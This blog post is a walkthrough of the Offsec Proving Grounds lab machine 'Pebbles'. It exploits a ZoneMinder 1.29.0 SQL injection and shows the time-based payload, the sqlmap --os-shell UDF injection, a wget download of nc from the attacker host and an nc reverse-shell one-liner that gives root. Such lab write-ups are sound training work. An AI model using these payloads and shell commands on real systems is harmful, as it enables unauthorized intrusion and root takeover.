---
layout: post
title: "Offsec Proving Grounds - Pebbles Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-11-24
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, mysql]
img: ":2025-11-24-pebbles/Pasted-image-20251124143210.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Pebbles — Proving Grounds

**IP:** 192.168.199.52
**OS:** Ubuntu Linux
**Stack:** Apache 2.4.18 / ZoneMinder 1.29.0 / MySQL 5.7.30
**Vulnerability chain:** ZoneMinder 1.29.0 SQL injection in `limit` POST parameter → `sqlmap --os-shell` with UDF injection → OS command execution as root (MySQL misconfigured to run as OS root) → `nc` reverse shell → root

---

## 1. Overview

Pebbles runs ZoneMinder CCTV software on port 3305, a non-standard HTTP port. Version 1.29.0 is vulnerable to a stacked query SQL injection in the log query endpoint. The target database was configured to use a DBA account that also maps to the OS root user — a common misconfiguration on appliance-style deployments. `sqlmap` with `--os-shell` exploits this by injecting a UDF (user-defined function) shared library that enables OS command execution directly from within MySQL. Since the MySQL process runs as root, every command issued through the `os-shell` runs with root privileges. A standard `nc` one-liner retrieves a full root shell.

---

## 2. Reconnaissance

### 2.1 Port Scan

```bash
nmap -Pn -p- -O -sV -sS -sC -A 192.168.199.52
```

| Port | Service | Notes |
|------|---------|-------|
| 21 | FTP | vsftpd 3.0.3 |
| 22 | SSH | OpenSSH 7.2p2 Ubuntu |
| 80 | HTTP | Apache 2.4.18 — default page |
| 3305 | HTTP | Apache 2.4.18 — ZoneMinder |
| 8080 | HTTP | Apache 2.4.18 — Tomcat |

### 2.2 Web Enumeration

Ports 80 and 8080 returned unremarkable default pages. Port 3305 served a ZoneMinder console:

```
ZoneMinder Console - Running - default v1.29.0
```

Directory brute-force with dirb confirmed `/zm/` as the application root.

---

## 3. Vulnerability Identification

### ZoneMinder 1.29.0 — SQL injection in `limit` POST parameter (EDB-41239)

The log query endpoint at `/zm/index.php` passes the `limit` POST parameter directly into a SQL query without sanitisation. It supports stacked queries (multiple statements separated by `;`), enabling arbitrary SQL execution including the `SLEEP()` time-based injection that confirms vulnerability.

Test payload:

```
view=request&request=log&task=query&limit=100;(SELECT * FROM (SELECT(SLEEP(5)))OQkj)#&minTime=1466674406.084434
```

A five-second delay confirmed the injection point.

---

## 4. Exploitation

### Step 1 — Capture the POST request

I configured the browser to proxy through Burp, triggered the log query, and saved the request body to `post.txt`:

```
view=request&request=log&task=query&limit=100
```

### Step 2 — sqlmap OS shell via UDF injection

```bash
sqlmap -r post.txt --dbms mysql --os-shell
```

sqlmap confirmed the current MySQL user as `root@localhost`, then injected a UDF shared library (`sys_exec` / `sys_eval`) into the MySQL plugin directory and presented an interactive `os-shell` prompt:

```
os-shell> whoami
command standard output: 'root'
```

**Why it works:** MySQL was configured with `--user=root`, causing it to run the entire database process as the OS root account. The `--os-shell` flag leverages this by: (1) uploading a malicious shared library via stacked-query `SELECT INTO DUMPFILE`, (2) creating UDFs that wrap `system()` calls, and (3) using those UDFs to execute arbitrary OS commands. Since MySQL is root, every command executes with full OS privileges.

### Step 3 — Download nc and get a reverse shell

```bash
# On attacker: serve nc binary
cp /usr/bin/nc .
sudo python3 -m http.server 80
nc -lvnp 3305
```

```
os-shell> wget http://192.168.45.X/nc -O /tmp/nc
os-shell> chmod 777 /tmp/nc
os-shell> /tmp/nc 192.168.45.X 3305 -e /bin/bash
```

```
id
uid=0(root) gid=0(root) groups=0(root)
```

---

## 6. Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
pebbles
root
9f5fb98e60962b7976e014c299f550ae

inet 192.168.199.52/24
```

**local.txt:** not captured

---

## 7. What I Learned

**What worked:**
- Checking non-standard ports (3305) for web services — the interesting application wasn't on 80 or 8080
- Identifying the ZoneMinder version directly from the console banner, then searching ExploitDB immediately
- Using `sqlmap --os-shell` instead of manual UDF injection — the automation handled the file upload, library creation, and UDF registration cleanly
- Recognising that `root@localhost` as the current MySQL user means `--os-shell` will yield OS root without any additional privesc

**Key takeaway:**
When `sqlmap` reports that the current DB user is `root@localhost`, `--os-shell` is worth trying before any other approach — it skips the entire foothold-then-privesc chain if the database server is misconfigured to run as the OS root account. This is particularly common on self-hosted CCTV/NVR appliances like ZoneMinder where the installer defaults are not hardened for multi-user environments.

---

## 8. References

- EDB-41239 — ZoneMinder 1.29.0 SQL injection (`limit` POST parameter)
- sqlmap `--os-shell` with UDF injection
- MySQL running as OS root — privesc-free exploitation path
